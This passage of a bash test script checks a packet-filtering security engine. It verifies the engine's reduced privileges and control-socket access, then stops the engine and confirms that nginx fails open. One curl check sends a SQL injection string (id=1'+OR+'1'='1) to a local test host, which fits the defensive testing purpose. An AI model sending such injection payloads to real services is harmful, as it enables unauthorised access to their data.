# Only CAP_KILL (bit 5), kept for the break-in watch's kill step.
if [[ $uid == "$(id -u "$RUN_AS")" && $cap == 0000000000000020 && $nnp == 1 && $sec == 2 ]]; then
    pass "the engine runs as $RUN_AS with only CAP_KILL, no new privileges and seccomp"
else
    fail "engine uid=$uid CapEff=$cap NoNewPrivs=$nnp Seccomp=$sec"
fi
install -m 0755 build/engine-cli "$WORK/engine-cli"
out=$(runuser -u nobody -- env XDP_ENGINE_SOCKET="$XDP_ENGINE_SOCKET" "$WORK/engine-cli" list 2>&1 || true)
if [[ $out == *"Active Blocks"* ]]; then
    fail "an ordinary user got an answer from the control socket"
else
    pass "an ordinary user can't use the control socket ($out)"
fi
if ./build/engine-cli list >/dev/null 2>&1; then pass "root can"; else fail "root can't use the control socket"; fi

echo "== 6. nginx with the engine stopped"
kill "$ENGINE_PID"
wait "$ENGINE_PID" 2>/dev/null || true
ENGINE_PID=""
code=$(ip netns exec "$NS" curl -s -o /dev/null -w '%{http_code}' -m 5 --interface 10.202.1.120 --path-as-is \
    "http://$HOST_IP:$WEB_PORT/item?id=1'+OR+'1'='1" || true)
if [[ $code == 404 ]]; then
    pass "requests pass (fail open): an injection now reaches the app ($code)"
else
    fail "with the engine stopped nginx answered $code"
fi

echo
if [[ $failures -eq 0 ]]; then
    echo "all real-service checks passed"
else
    echo "$failures check(s) failed"
    exit 1
fi
